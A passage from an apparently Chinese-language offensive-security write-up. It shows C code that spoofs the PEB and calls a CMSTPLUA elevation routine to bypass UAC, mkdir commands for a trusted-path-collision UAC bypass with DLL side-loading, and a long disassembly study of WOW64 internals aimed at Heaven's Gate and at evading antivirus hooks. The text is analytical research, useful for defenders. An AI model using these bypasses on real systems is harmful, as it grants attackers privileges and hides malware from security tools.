    PEB_LDR_DATA *Ldr;
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters;
    ULONG SubSystemData;
    ULONG ProcessHeap;
    ULONG FastPebLock;
    ULONG AtlThunkSListPtr;
    ULONG IFEOKey;
    ULONG CrossProcessFlags;
    ULONG UserSharedInfoPtr;
    ULONG SystemReserved;
    ULONG AtlThunkSListPtr32;
    ULONG ApiSetMap;
};
typedef struct _LDR_DATA_TABLE_ENTRY32{
    LIST_ENTRY32 InLoadOrderLinks;
    LIST_ENTRY32 InMemoryOrderModuleList;
    LIST_ENTRY32 InInitializationOrderModuleList;
    ULONG DllBase;
    ULONG EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING32 FullDllName;
    UNICODE_STRING32 BaseDllName;
    ULONG Flags;
    USHORT LoadCount;
    USHORT TlsIndex;
    union{
        LIST_ENTRY32 HashLinks;
        ULONG SectionPointer;
    };
    ULONG CheckSum;
    union{
        ULONG TimeDateStamp;
        ULONG LoadedImports;
    };
    ULONG EntryPointActivationContext;
    ULONG PatchInformation;
} LDR_DATA_TABLE_ENTRY32, *PLDR_DATA_TABLE_ENTRY32;
int main(){
    void(WINAPI * pfnRtlInitUnicodeString)(PUNICODE_STRING DestinationString, PCWSTR SourceString) = (void(WINAPI *)(PUNICODE_STRING, PCWSTR))GetProcAddress(LoadLibrary("ntdll.dll"), "RtlInitUnicodeString");
    WCHAR lpExplorePath[MAX_PATH];
    ExpandEnvironmentStringsW(L"%SYSTEMROOT%\\explorer.exe", lpExplorePath, sizeof(lpExplorePath));
    mPEB32 *pPEB = (mPEB32 *)__readfsdword(0x30); //x64下改为__readgsdword(0x60)
    PLIST_ENTRY header = &(pPEB->Ldr->InMemoryOrderModuleList);
    LDR_DATA_TABLE_ENTRY32 *data = CONTAINING_RECORD(header->Flink, LDR_DATA_TABLE_ENTRY32, InMemoryOrderModuleList);
    // patch current image path + arguments
    pfnRtlInitUnicodeString(&pPEB->ProcessParameters->ImagePathName, lpExplorePath);
    pfnRtlInitUnicodeString(&pPEB->ProcessParameters->CommandLine, lpExplorePath);
    // patch loaded module name in PEB->LDR
    pfnRtlInitUnicodeString((PUNICODE_STRING)&data->FullDllName, lpExplorePath);
    pfnRtlInitUnicodeString((PUNICODE_STRING)&data->BaseDllName, L"explorer.exe");
    if (SUCCEEDED(fn_call_CMSTPLUA_shellexecute()))
        cout << "[!] successful" << endl;
    return 0;
};
```

### 透过信任路径碰撞达成提权

对于Windows内建的BitLockerWizardElev.exe磁碟加密工具，自身标注为需要管理员权限执行requireAdministrator和自动特权提升autoElevate的。特权自动提升的三个条件如下，其中前两个此时已满足了：

1. 执行程式需将自身配置为AutoElevation；
2. 程式档案具有有效数位签名；
3. 从可信任的系统目录被执行起来。

分析其导入表发现需要引入`FVEWIZ!FveuiWizard`和`FVEWIZ!FveuipClearFveWizOnStartup`，此时应使用DLL Side-Loading手段，撰写一个恶意DLL模组导出这俩函数并劫持执行流程。C:\Windows\System32和C:\Windows\SysWOW64无法被任意写入档案与创建资料夹是因为系统槽被配置了DACL，认证A过程中先用`GetLongPathNameW`从子进程路径中提取出NT Path长路径而后便以此长路径用`RtlPrefixUnicodeString`比较是否路径开头为上面那俩，就予以通过认证A。但在呼叫`GetLongPathNameW`取出NT Path长路径内部发生Windows路径正则化，使UAC特权服务在信任认证A中比对的路径是受路径正规化过后的长路径，使得C:\下不能创建或写入档案，但可以创建新资料夹。之后通过认证A和B后，consent.exe要唤醒用户授权弹窗，但`CreateProcessAsUserW`创建子进程时不是使用认证完毕的长路径来生成进程，而是以父进程给出的原始子进程路径来生成进程。于是：

```bash
mkdir "\??\C:\Windows \"
mkdir "\??\C:\Windows \System32\"
```

在上述创建的目录下放置同名恶意软件，运行后可自动提权，且有数位签名。

## 重建天堂之门：探索WOW64模拟机至夺回64位元天堂胜地

### 入门

32位程式托管于原生64位进程中运行的状态统称位WOW64进程。一个标准的WOW64进程的记忆体分布如下，挂载的DLL模组同时具有32位和64位两种模块。32位程式仅能使用32位DLL，但64位原生系统看不懂32位DLL发送的系统中断，所以记忆体中出现同名模组的32/64位模组同时挂载。

```
0   iexplorer.exe*32
    ntdll.dll*32
    wow64.dll
    wow64cpu.dll
    wow64win.dll
    TEB64
    TEB32
    PEB64
    PEB32
4GB ntdll.dll
8EB
```

当托管于WOW64进程中的32位程式呼叫32位模组导出函数，接着透过WOW64模拟层将32位Win32API请求翻译为对应64位模组请求，最终以64位模组对应API发出64位系统中断给64位系统，完成一次WOW64系统中断：

```
;SysWOW64下的ntdll32.dll 过渡层函数
.text:4B2F6A80                             ; __stdcall ZwResumeThread(x, x)
.text:4B2F6A80                                             public _ZwResumeThread@8
.text:4B2F6A80                             _ZwResumeThread@8 proc near             ; CODE XREF: EtwpCreateEtwThread(x,x)+2E↑p
.text:4B2F6A80                                                                     ; RtlSetProcessDebugInformation(x,x,x)+9F↓p ...
.text:4B2F6A80 000 B8 52 00 07 00                          mov     eax, 70052h     ; NtResumeThread 当前欲呼叫的系统函数识别码
.text:4B2F6A85 000 BA 30 8C 31 4B                          mov     edx, offset _Wow64SystemServiceCall@0 ; Wow64SystemServiceCall()
.text:4B2F6A8A 000 FF D2                                   call    edx ; Wow64SystemServiceCall() ; Indirect Call Near Procedure
.text:4B2F6A8C 000 C2 08 00                                retn    8               ; Return Near from Procedure
.text:4B2F6A8C                             _ZwResumeThread@8 endp
;通过WOW64模拟层
;System32下的ntdll64.dll
.text:000000018009F830                                             public ZwResumeThread
.text:000000018009F830                             ZwResumeThread  proc near               ; CODE XREF: EtwpCreateEtwThread+46↑p
.text:000000018009F830                                                                     ; RtlpWow64SuspendThread+AEED3↓p ...
.text:000000018009F830 000 4C 8B D1                                mov     r10, rcx        ; NtResumeThread
.text:000000018009F833 000 B8 52 00 00 00                          mov     eax, 52h ; 'R'
.text:000000018009F838 000 F6 04 25 08 03 FE 7F 01                 test    byte ptr ds:7FFE0308h, 1 ; Logical Compare
.text:000000018009F840 000 75 03                                   jnz     short loc_18009F845 ; Jump if Not Zero (ZF=0)
.text:000000018009F842 000 0F 05                                   syscall                 ; Low latency system call
.text:000000018009F844 000 C3                                      retn                    ; Return Near from Procedure
.text:000000018009F845                             ; ---------------------------------------------------------------------------
.text:000000018009F845
.text:000000018009F845                             loc_18009F845:                          ; CODE XREF: ZwResumeThread+10↑j
.text:000000018009F845 000 CD 2E                                   int     2Eh             ; DOS 2+ internal - EXECUTE COMMAND
.text:000000018009F845                                                                     ; DS:SI -> counted CR-terminated command string
.text:000000018009F847 000 C3                                      retn                    ; Return Near from Procedure
.text:000000018009F847                             ZwResumeThread  endp
```

在上述过程中，防毒软体使用API Hooking，挂钩经常被恶意使用的系统API，如`NtResumeThread`，修改其组合语言程式码片段前5字节为jmp，跳转至防毒设计的陷阱函数中扫描此次呼叫的参数是否恶意。

```
;NtResumeThread Hooked ntdll32
jmp hkNtResumeThread ;e9xxxxxx
mov edx,ntdll!Wow64SystemServiceCall
call edx
ret 8
nop

;hkResumeThread
;...
ret trampolineNtResumeThread;

;WOW64模拟层 trampolineNtResumeThread
mov eax,70052
jmp NtResumeThread+sizeof(jmp)

;NtResumeThread ntdll64
mov r10,rcx
mov eax,52h
test [SharedUserData+0x308],1
jne ntdll!NtResumeThread+0x15
syscall
ret
int 2e
```

上述过程只挂钩了ntdll32.dll，微软并不愿意攻击方或防守方直接挂钩64位DLL，且若`ntdll64!LdrLoadDll`被调用于挂载任何64位DLL至WOW64则自动拒绝。当WOW64进程在初始化阶段会进入`wow64!Map64BitDlls`函数，将所有系统常见的已知DLL如Kernel32、User32、GDI等攻击者常滥用的64位系统模组都先挂载一份到记忆体VAD中，但不在64位PEB的Ldr模组资讯中记录挂在了这些64位DLL模组。这等于熊在WOW64进程预先挂载并占用这些攻击者想用的64位DLL模组记忆体，无法在64位kernel32.dll模组想使用的地址上申请记忆体，任何天堂之门攻击想要用`ntdll64!LdrLoadDll`来挂载64位kernel32.dll就必定失败。

为了绕过这项保护，成功在WOW64进程中挂载64位DLL，可以先用`ntdll64!NtUnmapViewOfSection`把那块记忆体释放掉，接着用`ntdll64!LdrLoadDll`就能成功挂载了。但在Windows 10后导入了Control Flow Guard（CFG），使得上述方法失败，因为WOW64进程的64位空间里没有64位Bitmap能让攻击者想挂载的系统DLL的CFG能启用，导致DLL无法被挂载。

### WOW64模拟机初始化

任何WOW64进程一开始也是64位线程，通过64位`wow64cpu!RunSimulatedCode`将自身降为32位模式进程状态：

```
.text:000000006B101650                                ; void __fastcall RunSimulatedCode(__int64, __int64, __int64, __int64, char, int, __int64, int, __int64, __int64)
.text:000000006B101650                                RunSimulatedCode proc near              ; CODE XREF: BTCpuSimulate:loc_6B101D70↓p
.text:000000006B101650                                                                        ; DATA XREF: .pdata:000000006B106078↓o
.text:000000006B101650
.text:000000006B101650                                var_A8          = qword ptr -0A8h
.text:000000006B101650                                var_A0          = word ptr -0A0h
.text:000000006B101650                                var_98          = dword ptr -98h
.text:000000006B101650                                var_90          = qword ptr -90h
.text:000000006B101650                                var_88          = qword ptr -88h
.text:000000006B101650                                var_80          = qword ptr -80h
.text:000000006B101650                                var_78          = qword ptr -78h
.text:000000006B101650                                var_70          = qword ptr -70h
.text:000000006B101650                                var_68          = qword ptr -68h
.text:000000006B101650                                var_60          = qword ptr -60h
.text:000000006B101650                                var_58          = qword ptr -58h
.text:000000006B101650                                var_50          = dword ptr -50h
.text:000000006B101650                                var_48          = dword ptr -48h
.text:000000006B101650                                arg_0           = word ptr  8
.text:000000006B101650                                arg_8           = dword ptr  10h
.text:000000006B101650                                arg_10          = qword ptr  18h
.text:000000006B101650                                arg_18          = qword ptr  20h
.text:000000006B101650                                arg_20          = byte ptr  28h
.text:000000006B101650                                arg_30          = dword ptr  38h
.text:000000006B101650                                arg_34          = dword ptr  3Ch
.text:000000006B101650                                arg_38          = dword ptr  40h
.text:000000006B101650                                arg_40          = qword ptr  48h
.text:000000006B101650                                arg_48          = qword ptr  50h
.text:000000006B101650
.text:000000006B101650                                ; __unwind { // CpupSimulateHandler
.text:000000006B101650 000 41 57                                      push    r15
.text:000000006B101652 008 41 56                                      push    r14
.text:000000006B101654 010 41 55                                      push    r13
.text:000000006B101656 018 41 54                                      push    r12
.text:000000006B101658 020 53                                         push    rbx
.text:000000006B101659 028 56                                         push    rsi
.text:000000006B10165A 030 57                                         push    rdi
.text:000000006B10165B 038 55                                         push    rbp
.text:000000006B10165C 040 48 83 EC 68                                sub     rsp, 68h        ; Integer Subtraction
.text:000000006B101660 0A8 65 4C 8B 24 25 30 00 00 00                 mov     r12, gs:30h ;r12指向当前64位TEB结构地址
.text:000000006B101669 0A8 4C 8D 3D 00 31 00 00                       lea     r15, TurboThunkDispatch ; Load Effective Address
.text:000000006B101670 0A8 4D 8B AC 24 88 14 00 00                    mov     r13, [r12+1488h] ;64位TEB+1488h为32位TEB 该结构用于32位执行出WOW64模拟器最新运行状态的快照
.text:000000006B101678 0A8 49 81 C5 80 00 00 00                       add     r13, 80h        ; Add
.text:000000006B10167F
.text:000000006B10167F                                loc_6B10167F:                           ; CODE XREF: RunSimulatedCode+16E↓j
.text:000000006B10167F 0A8 41 0F BA 75 80 00                          btr     dword ptr [r13-80h], 0 ; Bit Test and Reset
.text:000000006B101685 0A8 72 37                                      jb      short loc_6B1016BE ; Jump if Below (CF=1)
.text:000000006B101687 0A8 41 8B 7D 20                                mov     edi, [r13+20h]
.text:000000006B10168B 0A8 41 8B 75 24                                mov     esi, [r13+24h]
.text:000000006B10168F 0A8 41 8B 5D 28                                mov     ebx, [r13+28h]
.text:000000006B101693 0A8 41 8B 6D 38                                mov     ebp, [r13+38h]
.text:000000006B101697 0A8 41 8B 45 34                                mov     eax, [r13+34h]
.text:000000006B10169B 0A8 4C 8B F4                                   mov     r14, rsp
.text:000000006B10169E 0A8 C7 44 24 04 23 00 00 00                    mov     dword ptr [rsp+0A8h+var_A8+4], 23h ; '#'
.text:000000006B1016A6 0A8 41 B8 2B 00 00 00                          mov     r8d, 2Bh ; '+'
.text:000000006B1016AC 0A8 41 8E D0                                   mov     ss, r8d
.text:000000006B1016AF 0A8 45 8B 4D 3C                                mov     r9d, [r13+3Ch]
.text:000000006B1016B3 0A8 44 89 0C 24                                mov     dword ptr [rsp+0A8h+var_A8], r9d
.text:000000006B1016B7 0A8 41 8B 65 48                                mov     esp, [r13+48h]
.text:000000006B1016BB 0A8 41 FF 2E                                   jmp     fword ptr [r14] ; Indirect Far Jump
.text:000000006B1016BE                                ; ---------------------------------------------------------------------------
.text:000000006B1016BE
.text:000000006B1016BE                                loc_6B1016BE:                           ; CODE XREF: RunSimulatedCode+35↑j
.text:000000006B1016BE 0A8 B9 2B 00 00 00                             mov     ecx, 2Bh ; '+'
.text:000000006B1016C3 0A8 8E D9                                      mov     ds, ecx
.text:000000006B1016C5                                                assume ds:nothing
.text:000000006B1016C5 0A8 8E C1                                      mov     es, ecx
.text:000000006B1016C7                                                assume es:nothing
.text:000000006B1016C7 0A8 8E E9                                      mov     gs, ecx
.text:000000006B1016C9                                                assume gs:nothing
.text:000000006B1016C9 0A8 4C 8B 05 88 2C 00 00                       mov     r8, cs:CpupUserSharedData
.text:000000006B1016D0 0A8 41 F6 80 8A 02 00 00 FF                    test    byte ptr [r8+28Ah], 0FFh ; Logical Compare
.text:000000006B1016D8 0A8 75 0B                                      jnz     short loc_6B1016E5 ; Jump if Not Zero (ZF=0)
.text:000000006B1016DA 0A8 41 B8 53 00 00 00                          mov     r8d, 53h ; 'S'
.text:000000006B1016E0 0A8 41 8E E0                                   mov     fs, r8d
.text:000000006B1016E3 0A8 EB 0E                                      jmp     short loc_6B1016F3 ; Jump
.text:000000006B1016E5                                ; ---------------------------------------------------------------------------
.text:000000006B1016E5
.text:000000006B1016E5                                loc_6B1016E5:                           ; CODE XREF: RunSimulatedCode+88↑j
.text:000000006B1016E5 0A8 65 4C 8B 04 25 00 00 00 00                 mov     r8, gs:0
.text:000000006B1016EE 0A8 F3 49 0F AE D0                             wrfsbase r8             ; Write FS Segment Base
.text:000000006B1016F3
.text:000000006B1016F3                                loc_6B1016F3:                           ; CODE XREF: RunSimulatedCode+93↑j
.text:000000006B1016F3 0A8 41 0F 28 85 F0 00 00 00                    movaps  xmm0, xmmword ptr [r13+0F0h] ; Move Aligned Four Packed Single-FP
.text:000000006B1016FB 0A8 41 0F 28 8D 00 01 00 00                    movaps  xmm1, xmmword ptr [r13+100h] ; Move Aligned Four Packed Single-FP
.text:000000006B101703 0A8 41 0F 28 95 10 01 00 00                    movaps  xmm2, xmmword ptr [r13+110h] ; Move Aligned Four Packed Single-FP
.text:000000006B10170B 0A8 41 0F 28 9D 20 01 00 00                    movaps  xmm3, xmmword ptr [r13+120h] ; Move Aligned Four Packed Single-FP
.text:000000006B101713 0A8 41 0F 28 A5 30 01 00 00                    movaps  xmm4, xmmword ptr [r13+130h] ; Move Aligned Four Packed Single-FP
.text:000000006B10171B 0A8 41 0F 28 AD 40 01 00 00                    movaps  xmm5, xmmword ptr [r13+140h] ; Move Aligned Four Packed Single-FP
.text:000000006B101723 0A8 41 8B 4D 30                                mov     ecx, [r13+30h]
.text:000000006B101727 0A8 41 8B 55 2C                                mov     edx, [r13+2Ch]
.text:000000006B10172B 0A8 41 83 65 80 FF                             and     dword ptr [r13-80h], 0FFFFFFFFh ; Logical AND
.text:000000006B101730 0A8 41 8B 7D 20                                mov     edi, [r13+20h]
.text:000000006B101734 0A8 41 8B 75 24                                mov     esi, [r13+24h]
.text:000000006B101738 0A8 41 8B 5D 28                                mov     ebx, [r13+28h]
.text:000000006B10173C 0A8 41 8B 6D 38                                mov     ebp, [r13+38h]
.text:000000006B101740 0A8 41 8B 45 34                                mov     eax, [r13+34h]
.text:000000006B101744 0A8 4C 8B F4                                   mov     r14, rsp
.text:000000006B101747 0A8 66 C7 44 24 08 23 00                       mov     [rsp+0A8h+var_A0], 23h ; '#'
.text:000000006B10174E 0A8 66 C7 44 24 20 2B 00                       mov     word ptr [rsp+0A8h+var_88], 2Bh ; '+'
.text:000000006B101755 0A8 45 8B 45 44                                mov     r8d, [r13+44h]
.text:000000006B101759 0A8 41 81 65 44 FF FE FF FF                    and     dword ptr [r13+44h], 0FFFFFEFFh ; Logical AND
.text:000000006B101761 0A8 44 89 44 24 10                             mov     [rsp+0A8h+var_98], r8d
.text:000000006B101766 0A8 45 8B 45 48                                mov     r8d, [r13+48h]
.text:000000006B10176A 0A8 4C 89 44 24 18                             mov     [rsp+0A8h+var_90], r8
.text:000000006B10176F 0A8 45 8B 45 3C                                mov     r8d, [r13+3Ch]
.text:000000006B101773 0A8 4C 89 04 24                                mov     [rsp+0A8h+var_A8], r8
.text:000000006B101777 0A8 48 CF                                      iretq                   ; Interrupt Return (use64)
```

### TurboThunkDispatch

```
.rdata:000000006B104770 AF 17 10 6B 00 00 00 00        TurboThunkDispatch dq offset TurboDispatchJumpAddressEnd
.rdata:000000006B104770                                                                        ; DATA XREF: RunSimulatedCode+19↑o
.rdata:000000006B104770                                                                        ; BTCpuTurboThunkControl:loc_6B101EB6↑r ...
.rdata:000000006B104778 AF 1C 10 6B 00 00 00 00        off_6B104778    dq offset Thunk0Arg     ; DATA XREF: BTCpuTurboThunkControl+A1↑w
.rdata:000000006B104780 51 1B 10 6B 00 00 00 00        off_6B104780    dq offset Thunk0ArgReloadState
.rdata:000000006B104780                                                                        ; DATA XREF: BTCpuTurboThunkControl+A8↑w
.rdata:000000006B104788 5F 1C 10 6B 00 00 00 00        off_6B104788    dq offset Thunk1ArgSp   ; DATA XREF: BTCpuTurboThunkControl+AF↑w
.rdata:000000006B104790 70 1C 10 6B 00 00 00 00        off_6B104790    dq offset Thunk1ArgNSp  ; DATA XREF: BTCpuTurboThunkControl+B6↑w
.rdata:000000006B104798 6C 1C 10 6B 00 00 00 00        off_6B104798    dq offset Thunk2ArgNSpNSp
.rdata:000000006B104798                                                                        ; DATA XREF: BTCpuTurboThunkControl+BD↑w
.rdata:000000006B1047A0 C6 1B 10 6B 00 00 00 00        off_6B1047A0    dq offset Thunk2ArgNSpNSpReloadState
.rdata:000000006B1047A0                                                                        ; DATA XREF: BTCpuTurboThunkControl+C4↑w
.rdata:000000006B1047A8 79 1C 10 6B 00 00 00 00        off_6B1047A8    dq offset Thunk2ArgSpNSp
.rdata:000000006B1047A8                                                                        ; DATA XREF: BTCpuTurboThunkControl+CB↑w
.rdata:000000006B1047B0 5B 1C 10 6B 00 00 00 00        off_6B1047B0    dq offset Thunk2ArgSpSp ; DATA XREF: BTCpuTurboThunkControl+D2↑w
.rdata:000000006B1047B8 4A 1C 10 6B 00 00 00 00        off_6B1047B8    dq offset Thunk2ArgNSpSp
.rdata:000000006B1047B8                                                                        ; DATA XREF: BTCpuTurboThunkControl+D9↑w
.rdata:000000006B1047C0 68 1C 10 6B 00 00 00 00        off_6B1047C0    dq offset Thunk3ArgNSpNSpNSp
.rdata:000000006B1047C0                                                                        ; DATA XREF: BTCpuTurboThunkControl+E0↑w
.rdata:000000006B1047C8 57 1C 10 6B 00 00 00 00        off_6B1047C8    dq offset Thunk3ArgSpSpSp
.rdata:000000006B1047C8                                                                        ; DATA XREF: BTCpuTurboThunkControl+E7↑w
.rdata:000000006B1047D0 82 1C 10 6B 00 00 00 00        off_6B1047D0    dq offset Thunk3ArgSpNSpNSp
.rdata:000000006B1047D0                                                                        ; DATA XREF: BTCpuTurboThunkControl+EE↑w
.rdata:000000006B1047D8 46 1B 10 6B 00 00 00 00        off_6B1047D8    dq offset Thunk3ArgSpNSpNSpReloadState
.rdata:000000006B1047D8                                                                        ; DATA XREF: BTCpuTurboThunkControl+F5↑w
.rdata:000000006B1047E0 93 1C 10 6B 00 00 00 00        off_6B1047E0    dq offset Thunk3ArgSpSpNSp
.rdata:000000006B1047E0                                                                        ; DATA XREF: BTCpuTurboThunkControl+FC↑w
.rdata:000000006B1047E8 46 1C 10 6B 00 00 00 00        off_6B1047E8    dq offset Thunk3ArgNSpSpNSp
.rdata:000000006B1047E8                                                                        ; DATA XREF: BTCpuTurboThunkControl+103↑w
.rdata:000000006B1047F0 75 1C 10 6B 00 00 00 00        off_6B1047F0    dq offset Thunk3ArgSpNSpSp
.rdata:000000006B1047F0                                                                        ; DATA XREF: BTCpuTurboThunkControl+10A↑w
.rdata:000000006B1047F8 64 1C 10 6B 00 00 00 00        off_6B1047F8    dq offset Thunk4ArgNSpNSpNSpNSp
.rdata:000000006B1047F8                                                                        ; DATA XREF: BTCpuTurboThunkControl+111↑w
.rdata:000000006B104800 8F 1C 10 6B 00 00 00 00        off_6B104800    dq offset Thunk4ArgSpSpNSpNSp
.rdata:000000006B104800                                                                        ; DATA XREF: BTCpuTurboThunkControl+118↑w
.rdata:000000006B104808 BE 1A 10 6B 00 00 00 00        off_6B104808    dq offset Thunk4ArgSpSpNSpNSpReloadState
.rdata:000000006B104808                                                                        ; DATA XREF: BTCpuTurboThunkControl+11F↑w
.rdata:000000006B104810 A0 1C 10 6B 00 00 00 00        off_6B104810    dq offset Thunk4ArgSpNSpNSpNSp
.rdata:000000006B104810                                                                        ; DATA XREF: BTCpuTurboThunkControl+126↑w
.rdata:000000006B104818 42 1B 10 6B 00 00 00 00        off_6B104818    dq offset Thunk4ArgSpNSpNSpNSpReloadState
.rdata:000000006B104818                                                                        ; DATA XREF: BTCpuTurboThunkControl+12D↑w
.rdata:000000006B104820 42 1C 10 6B 00 00 00 00        off_6B104820    dq offset Thunk4ArgNSpSpNSpNSp
.rdata:000000006B104820                                                                        ; DATA XREF: BTCpuTurboThunkControl+134↑w
.rdata:000000006B104828 53 1C 10 6B 00 00 00 00        off_6B104828    dq offset Thunk4ArgSpSpSpNSp
.rdata:000000006B104828                                                                        ; DATA XREF: BTCpuTurboThunkControl+13B↑w
.rdata:000000006B104830 F5 17 10 6B 00 00 00 00        off_6B104830    dq offset QuerySystemTime
.rdata:000000006B104830                                                                        ; DATA XREF: BTCpuTurboThunkControl+142↑w
.rdata:000000006B104838 C4 17 10 6B 00 00 00 00        off_6B104838    dq offset GetCurrentProcessorNumber
.rdata:000000006B104838                                                                        ; DATA XREF: BTCpuTurboThunkControl+149↑w
.rdata:000000006B104840 6F 19 10 6B 00 00 00 00        off_6B104840    dq offset ReadWriteFile ; DATA XREF: BTCpuTurboThunkControl+150↑w
.rdata:000000006B104848 BF 18 10 6B 00 00 00 00        off_6B104848    dq offset DeviceIoctlFile
.rdata:000000006B104848                                                                        ; DATA XREF: BTCpuTurboThunkControl+157↑w
.rdata:000000006B104850 16 1A 10 6B 00 00 00 00        off_6B104850    dq offset RemoveIoCompletion
.rdata:000000006B104850                                                                        ; DATA XREF: BTCpuTurboThunkControl+15E↑w
.rdata:000000006B104858 2B 18 10 6B 00 00 00 00        off_6B104858    dq offset WaitForMultipleObjects
.rdata:000000006B104858                                                                        ; DATA XREF: BTCpuTurboThunkControl+165↑w
.rdata:000000006B104860 32 18 10 6B 00 00 00 00        off_6B104860    dq offset WaitForMultipleObjects32
.rdata:000000006B104860                                                                        ; DATA XREF: BTCpuTurboThunkControl+16C↑w
.rdata:000000006B104868 79 17 10 6B 00 00 00 00        off_6B104868    dq offset CpupReturnFromSimulatedCode
.rdata:000000006B104868                                                                        ; DATA XREF: BTCpuTurboThunkControl+32↑r
.rdata:000000006B104870 C3 17 10 6B 00 00 00 00                        dq offset ThunkNone
```

其中最后一个函数`CpupReturnFromSimulatedCode`是32位走回64位元的第一个64位入口函数。当32位程式踩到任何32位系统函数要进行系统中断时，踩入该函数，对当前32位执行状态进行备份，接着跳入`TurboDispatchJumpAddressEnd`,，其内部以ntdll64.dll的函数进行仿真当前收到的32位系统中断。`TurboDispatchJumpAddressEnd`用于呼叫`wow64!Wow64SystemServiceEx`完成仿真32位系统中断，完成后从上次`CpupReturnFromSimulatedCode`备份的执行状态进行恢复，跳回上次32位程式呼叫Win32 API的返回地址并接着执行。

### NtAPI过渡层Trampoline

ntdll32的过渡层函数上面有，调用的`ntdll32!Wow64SystemServiceCall`如下：

```
wow64cpu.dll+6000 jmp 0033:wow64cpu.dll+6009
wow64cpu.dll+6007 add [rax],al
wow64cpu.dll+6009 jmp qword ptr [r15+000000F8] ;跳转至CpupReturnFromSimulatedCode
```

6000处区段暂存器CS值决定当前Intel晶片应当以哪一种指令集来解析Program Counter上的程式码，+6009h处开始的程式码就是Intel x64组合语言指令。不同CS暂存器值组合与意义为：

| 值 | 含义 |
| --- | --- |
| 0x23 | WOW64架构中32位执行模式 |
| 0x33 | 原生64位执行状态 |
| 0x1B | 原生32位执行状态 |

最后跳转的`CpupReturnFromSimulatedCode`用于备份当下32执行绪运行状态：

```
.text:000000006B101779                             CpupReturnFromSimulatedCode:            ; CODE XREF: sub_6B103024+4↓j
.text:000000006B101779                                                                     ; DATA XREF: BTCpuResetToConsistentState+96↓o ...
.text:000000006B101779 000 49 87 E6                                xchg    rsp, r14        ; Exchange Register/Memory with Register 将当前程式使用的32堆叠从暂存器RSP取出并放到暂存器R14 并将64位堆叠从暂存器R14取出作为接下来64位WOW64翻译阶段使用的当前主要对鞋
.text:000000006B10177C 000 45 8B 06                                mov     r8d, [r14] ;从32位执行绪堆叠上取出此次系统中断返回地址
.text:000000006B10177F 000 49 83 C6 04                             add     r14, 4          ; Add
.text:000000006B101783 000 45 89 45 3C                             mov     [r13+3Ch], r8d ;上面获取的返回地址存入暂存器R13保存的32位执行绪快照EIP 后者在wow64cpu!RunSimulatedCode中完成初始化
.text:000000006B101787 000 45 89 75 48                             mov     [r13+48h], r14d
.text:000000006B10178B 000 4D 8D 5E 04                             lea     r11, [r14+4]    ; Load Effective Address 当前系统函数参数位址
.text:000000006B10178F 000 41 89 7D 20                             mov     [r13+20h], edi ;下面这些都保存一份到32位执行绪快照记录
.text:000000006B101793 000 41 89 75 24                             mov     [r13+24h], esi
.text:000000006B101797 000 41 89 5D 28                             mov     [r13+28h], ebx
.text:000000006B10179B 000 41 89 6D 38                             mov     [r13+38h], ebp
.text:000000006B10179F 000 9C                                      pushfq                  ; Push Flags Register onto the Stack (use64)
.text:000000006B1017A0 008 41 58                                   pop     r8
.text:000000006B1017A2 000 45 89 45 44                             mov     [r13+44h], r8d
.text:000000006B1017A6                             ; Exported entry   9. TurboDispatchJumpAddressStart
.text:000000006B1017A6
.text:000000006B1017A6                                             public TurboDispatchJumpAddressStart
.text:000000006B1017A6                             TurboDispatchJumpAddressStart:          ; DATA XREF: .rdata:off_6B1048A8↓o
.text:000000006B1017A6 000 8B C8                                   mov     ecx, eax ;上述eax保存当前欲呼叫的系统函数识别码
.text:000000006B1017A8 000 C1 E9 10                                shr     ecx, 10h        ; Shift Logical Right 计算RCX
.text:000000006B1017AB 000 41 FF 24 CF                             jmp     qword ptr [r15+rcx*8] ; Indirect Near Jump 跳转Switch表TurboThunkDispatch
.text:000000006B1017AF                             ; ---------------------------------------------------------------------------
.text:000000006B1017AF                             ; Exported entry   8. TurboDispatchJumpAddressEnd
.text:000000006B1017AF
.text:000000006B1017AF                                             public TurboDispatchJumpAddressEnd
.text:000000006B1017AF                             TurboDispatchJumpAddressEnd:            ; CODE XREF: RunSimulatedCode+274↓j 仿真当前32位系统中断为64位系统中断
.text:000000006B1017AF                                                                     ; RunSimulatedCode+324↓j
.text:000000006B1017AF                                                                     ; DATA XREF: ...
.text:000000006B1017AF 0A8 8B C8                                   mov     ecx, eax ;当前欲呼叫的NtAPI系统函数识别码
.text:000000006B1017B1 0A8 49 8B D3                                mov     rdx, r11 ;32位参数起点 即C/C++的va_start
.text:000000006B1017B4 0A8 FF 15 2E 2A 00 00                       call    cs:__imp_Wow64SystemServiceEx ; Indirect Call Near Procedure
.text:000000006B1017BA 0A8 41 89 45 34                             mov     [r13+34h], eax ;放入32位执行绪快照记录EAX中
.text:000000006B1017BE 0A8 E9 BC FE FF FF                          jmp     loc_6B10167F    ; Jump
;...
.text:000000006B10167F                             loc_6B10167F:                           ; CODE XREF: RunSimulatedCode+16E↓j
.text:000000006B10167F 0A8 41 0F BA 75 80 00                       btr     dword ptr [r13-80h], 0 ; Bit Test and Reset
.text:000000006B101685 0A8 72 37                                   jb      short loc_6B1016BE ; Jump if Below (CF=1)
.text:000000006B101687 0A8 41 8B 7D 20                             mov     edi, [r13+20h] ;恢复32位执行绪快照记录
.text:000000006B10168B 0A8 41 8B 75 24                             mov     esi, [r13+24h]
.text:000000006B10168F 0A8 41 8B 5D 28                             mov     ebx, [r13+28h]
.text:000000006B101693 0A8 41 8B 6D 38                             mov     ebp, [r13+38h]
.text:000000006B101697 0A8 41 8B 45 34                             mov     eax, [r13+34h]
.text:000000006B10169B 0A8 4C 8B F4                                mov     r14, rsp
.text:000000006B10169E 0A8 C7 44 24 04 23 00 00 00                 mov     dword ptr [rsp+0A8h+var_A8+4], 23h ; '#'
.text:000000006B1016A6 0A8 41 B8 2B 00 00 00                       mov     r8d, 2Bh ; '+'
.text:000000006B1016AC 0A8 41 8E D0                                mov     ss, r8d
.text:000000006B1016AF 0A8 45 8B 4D 3C                             mov     r9d, [r13+3Ch]
.text:000000006B1016B3 0A8 44 89 0C 24                             mov     dword ptr [rsp+0A8h+var_A8], r9d
.text:000000006B1016B7 0A8 41 8B 65 48                             mov     esp, [r13+48h]
.text:000000006B1016BB 0A8 41 FF 2E                                jmp     fword ptr [r14] ; Indirect Far Jump 跳回32位原程式返回地址 写回CS为0x23
```

任意一个WOW64执行绪至少有两个独立的执行绪堆叠参与，分别为32位执行绪堆叠和64位执行绪堆叠，前者位WOW64执行绪程式本身使用的堆叠，后者只有从32位切回64位时才使用。

### 天堂翻译机核心

该核心即为`Wow64SystemServiceEx`。例如`NtOpenProcess`导出函数为：

```
